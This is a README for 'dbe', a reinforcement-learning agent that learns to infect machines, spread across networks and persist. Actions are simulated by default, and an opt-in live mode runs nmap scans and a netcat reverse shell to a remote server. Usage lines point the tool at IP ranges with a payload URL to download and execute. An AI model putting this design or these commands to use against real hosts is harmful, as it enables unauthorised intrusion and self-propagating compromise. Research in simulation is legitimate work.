# dbe

**Don't be evil.**

## Overview

The script is designed to simulate a cybersecurity scenario in which an agent learns to perform various actions in order to infect machines, perform self-healing, and propagate to other machines. The agent uses a Q-learning algorithm enhanced with curriculum learning, memory augmentation, and neuro-symbolic reasoning to improve its decision-making capabilities.

In simpler terms, the script is like a game where the agent learns to take actions to achieve a goal (in this case, infecting machines and spreading the infection). The agent uses a special kind of learning algorithm called Q-learning to figure out which actions are the best to take in each situation.

## How It Works

The script takes a list of IP addresses or bounded CIDR blocks and trains a Q-learning agent over a bounded number of episodes. Targets are validated, normalized, deduplicated, and sorted numerically before training; the payload URL, if provided, is downloaded with scheme, redirect, size, and timeout limits.

All actions are **simulated by default**: no nmap scan, netcat connection, or file copy occurs unless `--allow-live-actions` is set together with an explicit, non-default `--remote-server`. In live mode, scanning uses bounded worker counts and host timeouts, and command execution has a timeout. Self-healing remains a no-op simulation in both implementations.

Each training step chooses an action (exploration first, then long-term memory, symbolic rules, and learned Q-values), executes it to obtain a reward and a next state even when the action fails, then applies a SARSA Q-update and stores the experience in long-term memory. Exploration decays per episode; the Q-table is validated on load and saved atomically with `0600` permissions unless `--no-save` is set.

```mermaid
flowchart TD
    Start["CLI args + config.yaml"] --> Setup["setup_training"]

    Setup --> Targets["curriculum_learning_setup<br/>validate IPs/CIDR, cap 1024 hosts,<br/>numeric sort, dedupe"]
    Setup --> Payload["download_payload<br/>scheme + redirect checks,<br/>size and timeout caps"]

    Targets --> Episode["Episode loop: max_episodes"]
    Payload --> Episode

    Episode --> Target["For each target IP"]
    Target --> Guard{"step cap, state cap,<br/>memory check pass?"}
    Guard -- no --> Periodic
    Guard -- yes --> Choose["choose_action, in order:<br/>1. explore if rand below epsilon<br/>2. LTM best action<br/>3. symbolic rule: n below 10 -> 0,<br/>n below 50 -> 2, else 1<br/>4. argmax Q[s], else random"]

    Choose --> Action["take_action -> reward + next_state<br/>state advances even on failure<br/>0 infect, 1 heal, 2 propagate,<br/>3 self-awareness, 4 environment"]
    Action --> Gate{"ALLOW_LIVE_ACTIONS?"}
    Gate -- "false (default)" --> Sim["Simulated effect:<br/>no network or subprocess"]
    Gate -- "true + explicit remote server" --> Live["Live I/O behind bounds:<br/>nmap host timeout, worker cap,<br/>netcat timeout / connect_timeout"]

    Sim --> Update["SARSA update Q[s][a],<br/>store experience in LTM"]
    Live --> Update
    Update --> Target

    Periodic{"episode % 10 == 0?"}
    Periodic -- yes --> Propagate["propagate(ip_range)<br/>simulated unless opted in"]
    Periodic -- no --> Decay
    Propagate --> Decay["decay epsilon;<br/>atomic Q-table save every 100 episodes"]
    Decay --> Episode
    Episode --> Final["finalize_training:<br/>save Q-table atomically, 0600<br/>(unless --no-save)"]
```

## Requirements

- **Python 3.9+**
- **Libraries:** See `requirements.txt` for full list

### Installation

```sh
pip install -r requirements.txt
```

## Usage

The script can be run from the command line with various options to customize its behavior:

```sh
python main.py <ip_range> --payload-url <payload_url> [options]
```

### Required Arguments

- **ip_range:** One or more IP addresses to scan (space-separated)
- **--payload-url:** The URL of the payload to download and execute

### Optional Arguments

- **--remote-server:** The remote server to connect to (default: example.com)
- **--port:** The port to connect to on the remote server (default: 8080)
- **--load-model:** Load Q-table from previous training session
- **--no-save:** Do not save Q-table after training
- **--allow-live-actions:** Enable real network scanning and netcat execution (disabled by default; requires an explicit --remote-server)

### Examples

Start fresh training:
```sh
python main.py 192.168.1.1 192.168.1.2 --payload-url https://example.com/payload.sh
```

Resume from saved model:
```sh
python main.py 192.168.1.0/24 --payload-url https://example.com/payload.sh --load-model
```

## Configuration

Edit `config.yaml` to customize hyperparameters:

- **Learning parameters:** max_episodes, learning_rate, discount_factor, exploration_decay
- **Rewards:** success/failure rewards
- **Memory:** long-term memory capacity
- **Network:** remote server, port, connection/scan timeouts, bounded worker count, CIDR host limit
- **Simulation:** allow_live_actions (false by default; all infection and propagation is simulated unless explicitly enabled)
- **Logging:** log level, output file

### Learning Techniques

1. **Curriculum Learning:** Targets (individual IPv4/IPv6 addresses and bounded CIDR blocks, up to 1024 hosts) are sorted numerically by IP value.

2. **Memory Augmentation:** The agent maintains an indexed long-term memory (capacity: 1000) of past experiences, which it uses to make more informed decisions. Best actions are retrieved in O(1) time.

3. **Neuro-Symbolic Integration:** Symbolic reasoning rules guide action selection based on state progression:
   - States 0-10: Focus on infection
   - States 10-50: Focus on propagation
   - States 50+: Focus on self-healing

4. **Continuous Learning:** The agent continuously updates its Q-table throughout training with:
   - Decaying exploration probability (starts at 1.0, decays by 0.995 per episode)
   - Q-learning updates using SARSA (State-Action-Reward-State-Action)
   - Periodic model checkpoints every 100 episodes

5. **Model Persistence:** Q-tables are saved in JSON format for:
   - Resume training from checkpoints
   - Transfer learning to new scenarios
   - Analysis and visualization

### Actions

The agent can perform 5 actions:
- **try_infect (0):** Simulate compromising the target; with --allow-live-actions, run a netcat reverse shell to --remote-server:--port
- **perform_self_healing (1):** No-op self-healing simulation (does not copy files or restart the process)
- **propagate (2):** Simulate propagation; with --allow-live-actions, run a bounded nmap scan and attempt infection on hosts with open ports
- **check_self_awareness (3):** Monitor memory usage (max: 100MB)
- **explore_environment (4):** Gather hostname and IP information

### State Representation

States are defined by:
- **IP address:** Target machine identifier
- **State number:** Progression counter (0-10000)

State transitions depend on action taken:
- Infect: +1
- Heal: -1 (min 0)
- Propagate: ×2
- Self-aware: ÷2
- Explore: +5

## Features

✅ **Implemented:**
- Q-learning with SARSA updates
- Curriculum learning (IP sorting)
- Long-term memory with O(1) retrieval
- Neuro-symbolic reasoning rules
- Model persistence (save/load Q-tables)
- Configuration management (config.yaml)
- Comprehensive logging
- Input validation (IP addresses, URLs)
- Unit tests (pytest)
- Error handling and recovery

🔄 **Partial Implementation:**
- Payload download (validated and size-bounded, not integrated with exploitation)

❌ **Not Implemented:**
- Multi-task learning (single task only)
- Deep neural network function approximation
- Advanced vulnerability scanning beyond port checks
- Real exploitation in default mode (simulation only; explicit --allow-live-actions opts into live netcat/nmap behavior)

## Development

### Running Tests

```sh
pytest tests/ -v
```

### Code Structure

- `main.py` - Main Python agent implementation
- `src/main.rs` - Rust implementation of the agent
- `config.yaml` - Hyperparameter and simulation configuration
- `requirements.txt` - Python dependencies
- `tests/` - Unit test suite

### Python vs Rust

Both implementations share the core policy (numeric curriculum ordering, symbolic rules, state transitions, exploration-first action choice) and default to simulation; `--allow-live-actions` is required for live network activity. They are not feature-identical:

- `main.py`: full agent with `config.yaml`, validated payload download, bounded nmap scanning, and atomic Q-table persistence.
- `src/main.rs`: lightweight standalone Rust agent with hardcoded hyperparameters and no config file, payload download, or Q-table persistence; uses `ps`, `hostname`, and `ip` for environment checks.

### Logging

All operations are logged to `dbe.log` with timestamps and severity levels. Set log level in `config.yaml`.

# Disclaimer

THE SOFTWARE IS PROVIDED "AS IS", WITHOUT WARRANTY OF ANY KIND, EXPRESS OR IMPLIED, INCLUDING BUT NOT LIMITED TO THE WARRANTIES OF MERCHANTABILITY, FITNESS FOR A PARTICULAR PURPOSE AND NONINFRINGEMENT. IN NO EVENT SHALL THE AUTHORS OR COPYRIGHT HOLDERS BE LIABLE FOR ANY CLAIM, DAMAGES OR OTHER LIABILITY, WHETHER IN AN ACTION OF CONTRACT, TORT OR OTHERWISE, ARISING FROM, OUT OF OR IN CONNECTION WITH THE SOFTWARE OR THE USE OR OTHER DEALINGS IN THE SOFTWARE.

The use of our Software and any associated materials (including but not limited to code, libraries, scripts, and examples) is at your own risk. By using our Software, you understand and agree that you are solely responsible for your actions and the consequences thereof. We expressly disclaim any liability or responsibility for any harm resulting from your use of our Software, and by using our Software, you agree to this disclaimer and our terms of use.

Our Software is intended to be used for legal purposes only. It is your responsibility to stay compliant with all the local, state, and federal laws and regulations applicable to you when using our Software. You agree not to use our Software in an illegal manner or to infringe on the rights of others. You agree that you will not use our Software to commit a crime, or to enable others to commit a crime.

We are not responsible for any harm or damage caused by your use of our Software. You agree to indemnify and hold harmless the authors, maintainers, and contributors of the Software for any and all claims arising from your use of our Software, your violation of this disclaimer, or your violation of any rights of a third party.

If you do not agree with this disclaimer, please do not use our Software. Your use of our Software signifies your agreement with this disclaimer.

This disclaimer is subject to change without notice, and it is your responsibility to review this disclaimer periodically to ensure you are aware of its terms.
